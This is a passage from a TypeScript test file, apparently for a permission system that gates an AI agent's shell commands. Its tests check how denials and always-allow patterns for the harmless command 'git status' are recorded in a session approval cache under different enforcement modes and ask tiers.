    cache.recordDenial("root1")
    const { cache: after } = await runAsk("shadow", "git status", askBody(), { askTier: "human", cache })
    expect(after.denialCounts("root1")).toEqual({ consecutive: 1, total: 1 })
  })

  test("an enforce terminal ask-tier deny still records a denial", async () => {
    const cache = new SessionApprovalCache()
    const { cache: after } = await runAsk("enforce", "git status", askBody(), { askTier: "terminal", cache })
    expect(after.denialCounts("root1")).toEqual({ consecutive: 1, total: 1 })
  })

  test("human mode does not seed the session approval cache from an ask", async () => {
    const cache = new SessionApprovalCache()
    const pattern = "bash:git status"
    const { cache: after } = await runAsk("enforce", "git status", askBody(), {
      askTier: "human",
      cache,
      request: { always: [pattern] },
    })
    expect(after.has("root1", "bash", [pattern])).toBe(false)
  })
})
